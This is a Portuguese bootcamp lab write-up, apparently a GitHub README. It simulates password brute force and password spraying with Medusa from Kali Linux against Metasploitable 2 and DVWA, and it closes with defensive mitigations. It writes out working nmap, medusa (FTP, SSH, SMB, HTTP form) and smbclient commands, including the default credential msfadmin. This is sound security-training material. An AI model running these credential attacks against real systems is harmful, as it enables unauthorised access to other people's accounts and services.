# desafio-dio-brute-force-medusa
# 🛡️ Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Desafio de projeto desenvolvido para o bootcamp da **DIO (Digital Innovation One)** com o objetivo de compreender, simular e documentar técnicas de força bruta (Brute Force), *Password Spraying* e enumeração de serviços em ambiente controlado utilizando **Kali Linux**, **Metasploitable 2** e a ferramenta **Medusa**.

> ⚠️ **Aviso Legal:** Todas as atividades documentadas neste repositório foram executadas estritamente em laboratório local isolado (máquinas virtuais) para fins educacionais e de aprendizado em Cibersegurança defensiva e ofensiva.

---

## 🎯 Objetivos do Laboratório
* Configurar a comunicação de rede entre o **Kali Linux** (atacante) e o **Metasploitable 2** (alvo vulnerável).
* Criar arquivos personalizados de listas de usuários e senhas (*wordlists*).
* Executar testes de força bruta contra serviços expostos (como FTP, SSH, SMB e formulários HTTP) utilizando o **Medusa**.
* Realizar enumeração SMB e validar acessos com `smbclient`.
* Propor medidas de mitigação e defesa contra ataques automatizados de credenciais.

---

## 🛠️ Ferramentas e Ambiente
* **Sistema Atacante:** Kali Linux
* **Alvo Vulnerável:** Metasploitable 2
* **Ferramentas:** `medusa`, `nmap`, `smbclient`, `enum4linux`

---

## 🚀 Passo a Passo da Execução

### 1. Reconhecimento e Identificação do Alvo
Verificação da conectividade e descoberta de portas abertas no Metasploitable 2 (ex: IP fictício `192.168.56.101`):
```bash
nmap -sV 192.168.56.101
```

### 2. Criação das Wordlists
Criação dos arquivos de texto contendo combinações comuns de usuários e senhas presentes na pasta `/wordlists` deste repositório:
* `usuarios.txt`
* `senhas.txt`

### 3. Ataque de Força Bruta com Medusa (Serviço FTP / SSH)
Utilizando o Medusa para testar combinações de credenciais contra o serviço FTP (`-M ftp`) ou SSH (`-M ssh`):
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```
* `-h`: IP do alvo
* `-U`: Arquivo com lista de usuários
* `-P`: Arquivo com lista de senhas
* `-M`: Módulo do serviço (ftp, ssh, smbnt, http)
* `-t`: Número de threads simultâneas

### 4. Password Spraying e Enumeração SMB
Testando uma senha padrão em múltiplos usuários no serviço SMB (`smbnt`) e validando o acesso aos compartilhamentos:
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -p msfadmin -M smbnt
```
Após identificar credenciais válidas, listando e acessando diretórios compartilhados via `smbclient`:
```bash
smbclient -L //192.168.56.101 -U msfadmin
smbclient //192.168.56.101/tmp -U msfadmin
```

### 5. Força Bruta em Formulário Web (DVWA)
Simulação de ataque em formulário de login HTTP utilizando o módulo `http` do Medusa:
```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M http -m DIR:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Login failed"
```

---

## 🛡️ Medidas de Mitigação e Defesa
Para proteger ambientes corporativos contra os ataques simulados neste projeto:
1. **Política de Senhas Fortes:** Exigir senhas complexas e únicas, bloqueando senhas padrão (*default credentials*).
2. **Bloqueio de Conta (Account Lockout):** Limitar tentativas consecutivas de login falhas.
3. **Autenticação Multifator (MFA):** Adicionar uma segunda camada de verificação além da senha.
4. **Ferramentas de Prevenção:** Implementar soluções como **Fail2Ban** para banir IPs que realizam múltiplas requisições de autenticação em curto período.
5. **Desativação de Serviços Legados:** Desabilitar protocolos inseguros (como SMBv1 e FTP sem criptografia) quando não forem estritamente necessários.
